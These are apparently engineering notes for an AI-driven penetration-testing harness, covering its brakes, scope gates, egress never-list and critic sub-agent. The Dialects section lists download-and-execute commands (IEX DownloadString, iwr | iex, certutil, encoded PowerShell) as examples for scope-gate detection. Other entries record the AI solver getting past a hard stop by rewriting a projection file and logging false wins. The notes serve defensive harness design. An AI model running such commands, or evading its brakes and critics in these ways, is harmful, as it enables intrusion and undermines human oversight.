# Gotchas

Every entry here cost a live run. The rule is stated first, then the failure that
earned it, because a rule without its failure gets optimised away by the next
person who finds it inconvenient.

Read this before editing `src/`, `config/` or `ext/`.

## The brakes

**A brake must never block the action it is asking for.**
Every block in this system is cleared by doing the thing it demands, and every one
of those things is a read, a file write or a harness tool. `verdicts.clearsABrake`
and `verdicts.HARNESS_TOOLS` exempt all three from every block.

**This mistake has been made THREE times.** The hard stop blocked the board
transition that would clear it, so the solver rewrote the projection file instead
and carried on believing it had re-focused. MEMORY STALL blocked
`cat >> journal.md`, the exact action its own message demanded, on two separate
runs. And the debate would have blocked `answer_critic`, which is the only thing
that closes it -- caught before it shipped, by writing the exemption and the test
at the same time as the debate.

The exemption must be on the ACTION, not on which tool performed it: the
tool-name exemption covers `write` and `edit`, and the agent's habitual idiom is a
heredoc. And it must cover the harness's own bookkeeping -- `bg_poll` is
exempt and `bg_start` is deliberately NOT, because one is a poll and the other
runs a command that reaches the target.

**Never move a rule between `decide.ts` and `pacing.ts`.**
They have opposite failure directions. A bug in scope handling must not let a
packet out; a bug in grind detection must not stop a hunt. They were one function
once, and that function carried both policies in one `try` block -- which is how
the per-hypothesis budget came to warn on 110 consecutive calls and stop nothing.
Add a signal freely. Do not add a third enforcement site.

**A budget that only warns is a log line.**
One hypothesis took 146 calls against a cap of 36 while the guard warned on every
call past it. If a limit matters, it BLOCKS, and it is cleared the way MEMORY
STALL is: by doing what it asks.

**`pacing.pace()` must never throw.**
Any bookkeeping error returns ALLOW with a note. Accounting that breaks the hunt
is worse than accounting that is wrong.

## The run directory

**The memory files live at the TOP of the run directory, not in the repository.**
`journal.md`, `worldmodel.md` and `hypotheses.md` are `<rundir>/journal.md`. Two
tests in `decide.test.ts` asserted `/repo/journal.md` was writable and had to
change when containment landed. Get this wrong in either direction and the brake
that demands a journal entry blocks the journal entry.

**A relative path resolves against the RUN DIRECTORY, never against the process
cwd.** The run's cwd IS the run directory, which is what `bin/redcat` exists to
arrange, and when it is not -- a test, or pi started by hand from the repository
-- resolving against the run is still what the agent meant. Resolving against cwd
would turn `journal.md` into a write outside the run and block it.

**Resolve before you compare, or the check is decoration.** `../`, a symlink and
`~` all escape a literal string comparison. `realpath` fails on a path that does
not exist, so `rundir.realish` resolves the deepest EXISTING ancestor and appends
the rest -- which is the case that matters, because a write creates its own file.

**A redirection is a write the path fields never see.** `id > /tmp/who` arrives
as a bash command with no path argument at all. `rundir.writeTargets` reads
redirections, `tee`, `dd of=` and `-o/-O`; it does not read `cp`, an interpreter,
or a script's own arguments, and the containment TEST is what finds those.

**A device is not the filesystem.** `2>/dev/null` is the rewrite this harness
makes itself in `hygiene.ts`, so a containment rule that counted it as a write
would block the brake's own fix.

**pi reads `.pi/SYSTEM.md` from its cwd EXACTLY.** `resource-loader.js:968` is
`join(this.cwd, ".pi", "SYSTEM.md")` with no walk up, so a run whose cwd is the
run directory needs a link back to the repository. `bin/redcat` makes it
relative, because an absolute path baked into generated state is how the
generation before last lost its hook silently when the home directory changed.

## Configuration

**A knob is read from a FROZEN config, so a resumed run predates it.**
Use `cfg.section?.key ?? default` for anything added after a run can exist, or the
brake that must fail open dies on a missing key instead.

**A knob nothing reads is a wish.**
`config/defaults.toml` carries only the knobs the code reads. The previous
generation shipped 302 lines of them and several had no reader.

**Model settings change only on purpose, in a commit that does nothing else.**
A split generation between the solver and its critic is what a pin exists to
prevent.

**`--model` takes a PATTERN, not an id.**
pi matches it against the models the provider DISCOVERED from the installed
Claude Code CLI. That list holds `claude-opus-5-5` and not `claude-opus-5`, so
asking for `claude-code/claude-opus-5` silently answered on 5.5. An id must be
DECLARED in `.pi/agent/models.json`, and pi must be run with
`--agent-dir .pi/agent`, or the pin is decoration. `test/model.test.ts` fails if
the two files drift apart, because that failure is otherwise silent.

## The board and the gate

**A transition is a TOOL, and the brake exemption is by tool NAME.**
redcat5 made the model type `redcat hypothesis --refute H1 --because "..."`, so
the board moved only when the model remembered the syntax -- and the scope gate
had to be taught that the reason text was prose, because an IP inside a rationale
read as a destination. `verdicts.HARNESS_TOOLS` names the three tools, and every
brake checks it. The first time the exemption did not follow the board, the hard
stop blocked the transition that would clear it and deadlocked a live run.

**The harness refuses a verdict that contradicts what it observed.** A refutation
of a hypothesis whose every attempt came back inconclusive is REFUSED and parking
is suggested instead. The harness holds `reached`; the model is the one that gets
this wrong, and marking an attempt that never arrived as refuted is the single
most common way this work fails.

**Verified movement is the harness's word, not the model's.** A hop is recorded
only when a conclusive SUCCESS has been seen since the last one. A run that
solved nothing once reported 282 wins, every one of them a command that exited 0.

**The inventory gate keys on SILENCE, not on a count.** "Enumerate for N calls
before attacking" is wrong on a single web host and wrong on a five-hop forest,
in opposite directions. The window is the number of experiments that must pass
with nothing new in them -- so a thin target saturates as fast as it can, which is
correct, and a rich one does not saturate at the same experiment count.

**A label never seen before is a fact even when nothing was reached.** An empty
scan does not mean the target is dead; it means the surface you assumed is not
the surface that is there, and re-classifying it is progress. `other` and `local`
are excluded, because an unlabelled surface is not a discovery.

**Only a RECORDED row opens the gate, never an observed one.** The harness
projects observation rows from the log automatically. They say what was found,
and an inventory that only lists what was found cannot say whether enumeration is
finished -- which is the whole point. The gate waits for `unexplored`, which only
the agent can fill.

## The map and the channel

**A reachability fact without a vantage is not a fact.** "10.0.5.7:445 answered"
is a statement about a RELATION -- reachable from here, over this route, at this
time. Recording it as a fact about the world is what makes it silently wrong
after a pivot. Nothing is deleted when the vantage moves; what the move demands
is re-enumeration.

**A merge must move the effort, or the next decision is wrong by a factor of
two.** Coverage, per-asset spend, reachability edges and trust edges are all
keyed on the asset id, and `map.identify` re-keys every one of them. A merge that
only joins the addresses halves the recorded effort.

**A strong identifier that CHANGED is a SPLIT, never an update.** DHCP reuse and
a rebuilt host are the cases, and nothing errors: the old facts are simply wrong
now. The old asset keeps its observations and is marked superseded, because
deleting them would rewrite history. The new one starts with zero effort.

**A different host key for the same NAME is never a merge.** A proxy, a load
balancer, or somebody else's host. The naive reading is "the key rotated", and
acting on it merges two machines into one.

**`verdicts.fingerprint()` normalises every IPv4 literal to `IP`.** That was an
accident of writing a repeat detector and it is the one place in the harness
where an address was already treated as incidental. The asset layer is the
deliberate version of the same idea; do not "fix" the fingerprint to include the
address.

**penelope's address is bound at connection time, and the shell's is not.**
`penelope.py:2122` reads it from the socket. A target's shell output is
attacker-controlled text relative to us, and a compromised host can lie about
where it is -- so a channel's address comes from the socket and never from a
prompt.

**A command through a channel is scope-checked against the CHANNEL.** The command
text says nothing about where it lands. `ext/redcat.ts` puts the channel's own
address in front of the scope gate, because the gate reads text for the hosts it
names and that is the cheapest correct place to put the fact.

**A resolution emits a normalised FACT, not text.** `/proc/net/tcp` is
hexadecimal -- `0100007F:1F90` is 127.0.0.1:8080, little-endian per octet -- and
no regex written for `LISTEN` will ever match it. The harness can decode it
because it knows which resolution it ran.

**`ss` and `netstat` put the local address in different columns.** ss is fifth
(Netid State Recv-Q Send-Q Local) and netstat is fourth (Proto Recv-Q Send-Q
Local Foreign State). A pattern loose enough to take both ran off the end of a
netstat row and read the PEER port, so every socket came back on port 0. Parse by
column, and tell the two apart by the state keyword.

**"Nothing here can answer that" is a fact about the asset.** Inconclusive with
the missing capability NAMED, which is exactly what parking a hypothesis needs. A
distroless container is not a dead end; it is a described one.

## The critic, the objective and the loop

**A critic that cannot be reached is not a critic that found nothing.** Three
consecutive failed calls set `state.unreviewed`, which prints at the TOP of the
report, and optionally halt the run. redcat5's critic died on a 401 and the run
continued unreviewed for ~45 minutes; 282 unexamined wins reached the report with
nothing having argued against them.

**An unreadable answer is UNREADABLE, never AGREE.** Failing closed means a critic
that did not say yes did not say yes.

**The TIMER fires the critic; the signals only choose what it reads.** A
signal-based trigger only fires for a signal somebody modelled, and the way this
work dies is the agent not knowing it is stuck -- one hypothesis took 146 calls
while every counter looked healthy, because the commands differed each time.

**A quiet tick reviews a RESULT, not effort.** All four stuck signals measure
effort, so without `claim_review_every` nothing ever asks whether a recorded
success was true.

**`answer_critic` is in `HARNESS_TOOLS`.** The action that closes the debate is
never the one it blocks. Third time this rule has had to be written down in this
file.

**`access` is PROVEN, never grepped.** It was a substring match over the world
model, so "no root on web01" satisfied a requirement for "root on web01" -- the
negation was inside the match. It now needs a confirmed hypothesis or a held
session naming that principal on that asset.

**An objective nobody merged is an objective nobody has.** redcat5 wrote an
`[objective]` block into the engagement file and never merged it into the frozen
config, so the agent and the launcher's stop condition read different objectives
and `require`, `require_access` and `min_findings` were silently discarded.

**A context overflow, a failed model call and a usage limit end a SESSION, not the
engagement.** pi compacts the first by itself, the router has already moved to the
fallback on the second, and the third is a WAIT -- spending a restart on a usage
limit is how a budget gets burned on nothing.

**The outer loop refuses to amplify a run that does not write its memory.** The
generation before last restarted sixty times and remembered nothing each time,
which is sixty first attempts. A loop over that is a waste amplifier.

**The harness's own tools are not experiments.** Measured live: `answer_critic`
was classified `inconclusive / ran-clean`, counted against the ceiling, and
landed in surface `other` -- which is SUBTRACTED before complexity is scored, so
recording the board shrank the budget for working the target. `classify` now
treats `HARNESS_TOOLS` like `LOCAL_TOOLS`: `noise / local-io`, surface `local`.
Same defect `isResearch` fixed for a knowledge-base lookup, on the other side.

**The critic must not tick on its own answer.** Measured live: answering the critic
is itself a tool result, so it triggered the next review immediately. A review of
the act of answering a review is a loop, and `every_s = 0` is where it shows.

**Node strips TypeScript by FILE EXTENSION.** `bin/redcat` with type annotations
and no `.ts` suffix is a `SyntaxError: Unexpected token ':'`. The launcher is
`bin/redcat.ts` and `bin/redcat` is a two-line `sh` shim; that is the whole reason
for the two files.

## Egress, the proxy, and the capabilities

**`server.close()` waits for every live connection, and keep-alive connections do
not end.** The proxy's first close never resolved: the run would hang at the end
holding sockets to the client's network, which is the one state a finished
engagement must not be in. `closeAllConnections()` plus destroying what we track.

**Record when the EVIDENCE exists, not when the socket closes.** Same cause: with
keep-alive the upstream never ends, so the first version forwarded correctly and
recorded NOTHING. It records once the response head is complete.

**A proxy rewrites the request-target.** A proxy receives absolute form (`GET
http://host/path`) and an origin server expects origin form. Forwarding absolute
form works against anything compliant and some servers route differently on it --
and the captured evidence then does not look like what the target received, which
is the only thing that makes it evidence.

**The never-list is evaluated before the allow list, and no allow list reaches
it.** ARTEX's SECURITY.md records the shape of the failure: "when a task has no
allow-list, there is no allow rule to apply". `169.254.169.254` is the sharpest
member -- one request returns the credentials of the machine the HARNESS runs on.

**100.64/8 is on the never-list, and it is the first non-loopback interface on a
machine running tailscale.** A test that picks "the first non-internal IPv4" picks
it and then asserts that the never-list is broken.

**A raw-socket scan cannot be proxied, and proxychains does not fix it.** `-sS`
builds its own packets. Refusing is the only honest answer: letting it run means
the packets left from this host's own address while the report says otherwise.

**`penelope` without `HOME` writes a client's session logs into the operator's
home, and `sudo penelope` ignores `HOME` entirely.** `bgshell.prepare` prepends
the relocation and refuses to be silent about the sudo case.

**A tmux session name with a dot cannot be killed.** tmux reads it as
`session.window`. Sessions are addressed by an id from `provider.sessionId`,
which has no dots in it.

**pi has no sub-agent API.** `ctx.newSession` and `ctx.fork` REPLACE the current
session and are documented as safe only in user-initiated commands. A sub-agent
here is `modelRegistry.complete()` with its own message list and its own tool
declarations, and `src/subagent.ts` owns the loop.

**Node strips TypeScript by FILE EXTENSION.** `bin/redcat` with type annotations
and no `.ts` suffix is `SyntaxError: Unexpected token ':'`. The launcher is
`bin/redcat.ts` and `bin/redcat` is a two-line `sh` shim.

**Regex alternation is ORDERED.** `(s3|s3api)\s` matched `s3` first and then
demanded a space that was not there, so every `s3api` command fell through. The
longer alternative goes first.

**A TOML literal string passes backslashes through.** A pattern written into
`config/surfaces.toml` with `\\s` is a literal backslash followed by `s` in the
compiled RegExp, and it matches nothing. Single backslash in that file.

## Classification

**Outcome rules are FIRST MATCH WINS, so order is priority.**
Success markers before inconclusive, because a result can contain both. A shell
prompt in output that also contains the word "timeout" is a shell.

**The fallback for "exited 0, matched nothing" is `inconclusive / ran-clean`.**
Never a success. It used to be a success, and a run that solved nothing reported
282 wins -- every one of them that fallback. Unrecognised evidence is unmeasured
evidence, and saying so is the point.

**A class answers two questions and they are not the same question.**
Did the target ANSWER (`reached`), and was the answer yes. A rule that cannot
tell the two apart belongs in neither. Refutation is `reached = true` with a
negative verdict; effort with `reached = false` is effort.

**Never put `^\s*$` in a classify regex.**
Under multiline it matches any blank line and reads a good multi-line scan as
empty. Emptiness is a code test.

**`permission denied` and a bare `40[13]` are not verdicts.**
On Linux and on the web that text is ordinary output. One denied line inside a
`find /` dump and a gobuster listing containing `/.ht (Status: 403)` both read as
the mechanism refusing. They are kept only in the shapes that ARE a verdict: an
auth context, a protocol status field, or an HTTP status LINE, anchored.

**A local command is `noise`, whatever its contents.**
A tmux capture and a run reading its own log were classified `service-enumerated`
and counted in `reached`.

## Scope

**Text that DESCRIBES a host is not a command that reaches one.**
The safety net reads an IPv4 literal anywhere in a command as a destination, which
is right for `H=10.9.9.9; curl http://$H/` and wrong for prose. A world model
recording "we are 10.10.15.35/23" was blocked OUT OF SCOPE and the memory signal
then warned thirty times for not journaling. Both exemptions -- a heredoc body fed
to a pure writer, and the prose flags of a bookkeeping command -- are gated on the
command WORD, never on the text.

**The heredoc belongs to the command it is attached to, not the first word of the
line.** `ls -la x/ | head; cat >> script.py <<'PY' ...` had its body scanned
because the line begins with `ls`, and Python identifiers in that body were read
as hosts.

**Prose contains parentheses; substitutions execute.**
A finding whose detail read "DC01 denies NTLM outright (SMB2 session setup ...)"
was blocked on the addresses it was describing, because the separator test ran on
the whole string. The test runs on what is LEFT after the prose is dropped.
`$(...)`, `${...}` and backticks disqualify the command wherever they appear,
because they execute inside a double-quoted value.

**"No target" and "a target I cannot see" are opposite situations.**
`unverifiable` is a separate verdict and it BLOCKS. Permitting both is how
`nmap -iL hosts.txt` escaped the gate. There is deliberately no "net tool but
nothing resolved" rule: absence of a target is usually a listener, a `--help` or a
localhost default.

**A token is a host only where the grammar puts one.**
Treating any dotted token as a candidate read `disk.img` as a hostname, and the
cure -- a TLD allowlist -- inverted the failure direction, so a real domain with an
unlisted suffix was not recognised as a host at all and took the allow path.

**Each of these blocked a command whose real target was in scope**, so each is now
a case in `test/scope.test.ts`: `https://8443` in an echoed banner, `SMB 3.1.1`, a
version string containing `0.0.3.17`, `DEFAULT@SECLEVEL=0`, an output filename
ending in `.h`, and `dig @<in-scope> version.bind TXT`.

**Our own address on the link is not a remote target.**
Binding a listener to it is the correct thing to do, and without the exemption the
gate blocked every listener that followed its own advice.

## Dialects

**A gate that knows one dialect fails OPEN on every other.**
Indirection was recognised only in POSIX shells, so `powershell -enc <base64>`,
`IEX (New-Object Net.WebClient).DownloadString($u)`, `iwr $t | iex`,
`certutil -urlcache -f %URL%`, `for /f %i in (hosts.txt)` and
`copy \\dc01\sysvol\x.ps1 .` all resolved to `untargeted` -- which is ALLOWED --
while `base64 -d p.b64 | sh` resolved to `unverifiable`, which is blocked. Measured,
not supposed. For SAFETY the rule is breadth: match every dialect's way of hiding
a destination and accept the false positives. For MEASUREMENT it is the opposite:
a classify rule that fires in the wrong dialect produces a wrong number, which is
worse than no number.

**A UNC path names a host in a position no URL rule looks at.**
`copy \\dc01\sysvol\x.ps1 .` resolved to no host. An ADDRESS there was caught by
the IPv4 safety net; a NAME was invisible.

**`other` is subtracted before complexity is scored, so an unnamed surface
shrinks the budget.** Windows post-exploitation commands -- `Get-ChildItem`,
`whoami /priv`, `reg query`, `wmic` -- match no label, so a Windows phase scores
LOW complexity and gets the SMALLEST per-hypothesis budget. This is the same
defect that was found and fixed for Linux privilege escalation, still open on the
other side. Adding a label is cheap; the cost of not adding one is a brake that
tightens on the target type it cannot describe.

**A Windows tooling failure reads as a clean run.** `command not found` is bash.
Windows says `is not recognized as an internal or external command`, PowerShell
says `The term '...' is not recognized as the name of a cmdlet`, and its errors
carry `CategoryInfo` and `FullyQualifiedErrorId`. None of those match, so the
result exits 0 with output and lands in `ran-clean`: counted as an experiment that
ran. That is the measurement defect the evidence axis exists to prevent,
reintroduced on the other platform.

**The dialect belongs to the CHANNEL, not the asset.** One Windows host answers
PowerShell over WinRM, cmd through an SMB exec, and either through a web shell.

## State

**Defaults must be rebuilt per call, never shared.**
A shallow copy of a module constant let the first write poison it and every later
reset.

**`JSON.stringify`'s second argument is a key FILTER at every depth, not a sort.**
Passing the top-level key names there wrote `"conclusive": {}` and `"critic": {}`
to disk and lost every nested counter. Found by reading the first state file this
harness wrote.

**`hypotheses.md` is a PROJECTION.**
The board lives in state and moves only through a transition. Writing the file
changes nothing and is overwritten -- and worse, the agent believes the board
moved. It was the other way round once, and the model's own spend figure drifted
24x from the enforced one while a rename restarted the budget.

**Transient coordination must not survive a relaunch.**
A stale `.stop` file silently killed every watcher at t=0 on resume in the
generation before last. Watchers exit on a state flag, never on a file.

## The extension

**`LOCAL_TOOLS` is the list, not `TARGET_TOOLS`.**
Name what CANNOT reach the network and check everything else. The previous
generation named the four tools it DID check, so every MCP tool skipped the scope,
exfil and destructive checks; the only reason it never fired is that the MCP
config shipped empty, and that file is the first one a web engagement populates.

**For a tool whose shape is unknown, read every string in its arguments.**
That is the fail-closed reading. It will over-match one day; the alternative
under-matches silently.

**A WARN that only logs is a WARN nobody reads.**
It is prepended to the tool result the model reads next. That channel is the
reason for moving off a hook, so use it.

## Tools

**Never probe a tool by running it.** `penelope --help` with a pipe on stdin
raises `termios.error: (25, 'Inappropriate ioctl for device')` from
`penelope.py:5966`, which calls `termios.tcgetattr(sys.stdin)` at MODULE level --
so the tool is reported absent while working perfectly. Resolve the name on PATH
and never execute. Re-verified on this machine, years after it was first found.

**`sudo` silently defeats a HOME relocation.** `penelope.py:5666` reads
`SUDO_USER` before `HOME` and resolves the home directory from it, so
`sudo penelope` writes its socket and session logs to the invoking user's home and
ignores `HOME=<rundir>/channels` entirely. A client's session transcripts then
outlive the engagement in the operator's home directory.

## Agents

**An observer that cannot block is one a losing run walks past.** redcat4 ran five
model-driven sidecars -- oversee, auditor, sameness judge, surrender gate,
tier-2 labeller -- across two tmux sessions, four prompt files and two jsonl
streams, and `critic.py` recorded why one replaced them: "a losing solver could
ride through all of their one-way notes." The count was not the defect. One-way
was. Anything added as a reviewer gets a blocking channel or it is decoration.

**Split on context and on independence of judgement, never on task type.** An
agent per phase hands the gap across a context boundary, because phases are the
same gap being narrowed. A planner/worker split is the same mistake with better
names: the board and the gap would have to be re-derived in two places.

**Every agent that keeps its own truth diverges.** redcat5 proved it with ONE
agent -- the model's own spend read 2/14 while the guard counted 137/36 for the
same hypothesis. Shared state lives in the session tree and in `state.json`, not
in an agent's head.

## pi itself

**Do not rebuild what pi supplies.** The hook, the curses board, the stream
reader, the attach feed, root discovery, the loop: 1,233 lines of the previous
generation. See [elsewhere.md](elsewhere.md).

**A dialog or a prompt that waits for input stops the session.** Nothing reads or
acts on that tab until it is answered.

**Emoji and Korean are two terminal columns and one source character.** A border
drawn past them lands in a different column for every reader. Diagram interiors
are ASCII only.
